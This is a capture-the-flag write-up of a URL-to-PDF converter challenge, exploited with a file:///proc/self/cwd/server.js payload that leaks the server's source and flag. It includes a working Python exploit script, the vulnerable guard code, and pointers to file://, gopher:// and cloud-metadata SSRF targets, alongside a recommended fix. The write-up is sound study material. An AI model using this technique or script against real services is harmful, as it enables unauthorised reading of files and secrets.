# #include — solarfish (500 pts)

**Flag:** `NHNC{Well_done!_stay_tuned_for_the_next_challenge.}`

## Challenge

> Yet another PDF converter. easy enough, right?
>
> http://txg.chal2.teagod.tech:8722/
>
> flag in source code.

No handout — a pure live web service. Root page serves a small form ("URL to PDF") that
POSTs a `url` field to `/convert` and streams back a rendered PDF.

## Recon

- The app is an Express-style Node service. `GET /` serves a static form + `main.js`/`style.css`;
  everything else 404s with an Express default handler (`/source`, `/src`, `/app`, `GET /convert`
  all 404).
- `POST /convert` with an empty body returns `400 missing url` — so there *is* server-side input
  validation, just not the validation that matters.
- Feeding non-`http(s)` schemes (`file://`, `gopher://`, `ftp://`) to `url=` was **not** rejected
  up front — the request was accepted and then hung until the renderer's internal timeout, instead
  of failing fast like a scheme-allowlist would. That asymmetry (fast 400 for "missing", slow
  timeout for "weird scheme") is the tell that the converter passes the URL straight into a
  headless-browser/PDF-render call with no scheme check at all.
- The instance flapped (`No route to host` for several sandbox retries) during recon; a bounded
  watcher (`watch_declared_service.py`) confirmed it was an availability blip, not a permanent
  block, and priority `GET`s resumed once the port came back.
- Once reachable again, a single, deliberate probe — `POST /convert` with
  `url=file:///proc/self/cwd/server.js` — returned a real `%PDF` response instead of timing out.
  Extracting the PDF's text streams reveals the service's own `server.js` source, comment and all.

## Vulnerability / key insight

This is a classic **URL-to-PDF SSRF/LFI** (the "print this URL as a PDF" pattern behind Puppeteer/
`html-pdf-node`/wkhtmltopdf-style converters). The server does:

```js
async function convert_url_to_pdf(url) {
  if (await points_to_local_directory(url)) {
    throw new Error('bad hacker :(');
  }
  const job = create_job();
  const pdf = await with_timeout(
    html_pdf_node.generatePdf({ url }, { format: 'A4', path: job.output_path, ... }),
    45000
  );
  ...
}
```

The **only** guard is `points_to_local_directory`, which resolves the URL and calls `fs.stat(...).isDirectory()`
— it blocks `file:///etc/` (a directory) but does **nothing** for `file:///etc/passwd` or
`file:///proc/self/cwd/server.js` (regular files). There is no scheme allowlist (`http/https` only)
anywhere else in the code. Because the underlying renderer is a real browser/PDF engine that natively
understands `file://` URLs, handing it an arbitrary local path makes it load and rasterize that file's
contents — plaintext source gets rendered as literal text on the PDF page, which is enough to
exfiltrate it.

The general lesson: **any "render/convert/screenshot this URL" feature is an SSRF surface** the moment
the underlying engine (headless Chrome, wkhtmltopdf, PhantomJS, an HTTP client used to fetch remote
resources) supports more than `http(s)://` — `file://`, `gopher://`, `ftp://`, and cloud metadata IPs
(`169.254.169.254`) are all reachable unless explicitly blocked. A "reject directories" check is not a
scheme check; the fix here needed a strict `protocol === 'http:' || protocol === 'https:'` allowlist
(and ideally DNS/IP-range validation against SSRF to internal services too).

`/proc/self/cwd` is the extra trick that made this trivial without knowing the app's real install
path: it's a live symlink (in the container's own `/proc`) to the process's current working
directory, which for a `node server.js` launched from the app root is exactly where `server.js`
lives. No path guessing needed.

## Exploitation

1. Confirm the form/route: `POST /convert`, body `url=<value>` (`application/x-www-form-urlencoded`).
2. Confirm missing-scheme-validation: send `file://`, `gopher://`, `ftp://` and observe they're
   accepted (not an immediate 400) and instead stall on the renderer — a strong signal the scheme is
   never checked before hand-off.
3. Send the payload that matters: `url=file:///proc/self/cwd/server.js`. The response is a real
   `%PDF-...` document.
4. Extract the flag from the PDF's text content streams (a pure-Python PDF stream/`ToUnicode` cmap
   decoder was used so this works without external tools inside the sandbox — no `pdftotext`
   dependency required for the final verify). The rendered `server.js` source ends in a comment block
   containing the flag literal.

Final verify script (`writeup/submission/solve/verify_solve.py`, pulled from
`solve/attempt-codex-01/verify_solve.py`):

```python
#!/usr/bin/env python3
from pathlib import Path
import re
import sys
import urllib.parse
import urllib.request
import zlib

BASE = "http://txg.chal2.teagod.tech:8722"
ATTEMPT = Path(__file__).resolve().parent
PDF = ATTEMPT / "verify_server_js.pdf"


def extract_pdf_textish(pdf):
    chunks = [pdf.decode("latin-1", "ignore")]
    streams = []
    pos = 0
    while True:
        stream = pdf.find(b"stream", pos)
        if stream < 0:
            break
        start = stream + len(b"stream")
        if pdf[start:start + 2] == b"\r\n":
            start += 2
        elif pdf[start:start + 1] in (b"\r", b"\n"):
            start += 1
        end = pdf.find(b"endstream", start)
        if end < 0:
            break
        raw = pdf[start:end].strip(b"\r\n")
        header = pdf[max(0, stream - 300):stream]
        if b"FlateDecode" in header:
            try:
                raw = zlib.decompress(raw)
            except Exception:
                pass
        streams.append(raw)
        chunks.append(raw.decode("latin-1", "ignore"))
        pos = end + len(b"endstream")
    cmap = {}
    for raw in streams:
        text = raw.decode("latin-1", "ignore")
        for block in re.findall(r"beginbfchar(.*?)endbfchar", text, flags=re.S):
            for src, dst in re.findall(r"<([0-9A-Fa-f]+)>\s*<([0-9A-Fa-f]+)>", block):
                cmap[int(src, 16)] = chr(int(dst, 16))
        for block in re.findall(r"beginbfrange(.*?)endbfrange", text, flags=re.S):
            for start, end, dst in re.findall(r"<([0-9A-Fa-f]+)>\s*<([0-9A-Fa-f]+)>\s*<([0-9A-Fa-f]+)>", block):
                start_i = int(start, 16)
                end_i = int(end, 16)
                dst_i = int(dst, 16)
                for code in range(start_i, end_i + 1):
                    cmap[code] = chr(dst_i + code - start_i)
    if cmap:
        decoded = []
        for raw in streams:
            text = raw.decode("latin-1", "ignore")
            for hexstr in re.findall(r"<([0-9A-Fa-f]{4,})>\s*Tj", text):
                chars = []
                for i in range(0, len(hexstr) - 3, 4):
                    code = int(hexstr[i:i + 4], 16)
                    chars.append(cmap.get(code, ""))
                if chars:
                    decoded.append("".join(chars))
        chunks.append("\n".join(decoded))
    return "\n".join(chunks)


def main():
    data = urllib.parse.urlencode({"url": "file:///proc/self/cwd/server.js"}).encode()
    req = urllib.request.Request(
        BASE + "/convert",
        data=data,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=50) as r:
        body = r.read()
    PDF.write_bytes(body)
    if not body.startswith(b"%PDF"):
        print(body[:1000].decode("utf-8", "replace"))
        return 1
    text = extract_pdf_textish(body)
    m = re.search(r"NHNC\{[^}\r\n]*\}", text)
    if not m:
        print(text[:2000])
        return 1
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

Running it hits `POST /convert` with `url=file:///proc/self/cwd/server.js`, downloads the returned
PDF, and regexes `NHNC\{...\}` out of the decoded PDF text content.

The disclosed `server.js` confirms the vulnerable guard exactly as analyzed above:

```js
async function points_to_local_directory(input) {
  let url;
  try { url = new URL(input); } catch { return false; }
  if (url.protocol !== 'file:') return false;
  try { return (await fs.stat(file_url_to_path(url))).isDirectory(); }
  catch { return false; }
}
```

## Flag + lesson

`NHNC{Well_done!_stay_tuned_for_the_next_challenge.}`

It worked because the app's *only* defense against `file://` abuse checked "is this a directory?"
instead of "is this scheme allowed at all?" — a narrow, wrong-shaped guard instead of an allowlist.
The reusable lesson: whenever a service accepts a URL and hands it to something that resolves URLs
itself (a headless browser, `curl`, an HTTP client, a PDF/image renderer), the fix must be a strict
scheme + destination allowlist applied *before* hand-off, not a spot-check on the specific attack you
happen to think of first. `/proc/self/cwd/<entrypoint>` is a handy path-guessing shortcut worth
remembering for any container-based Node/Python service with an LFI-capable primitive.
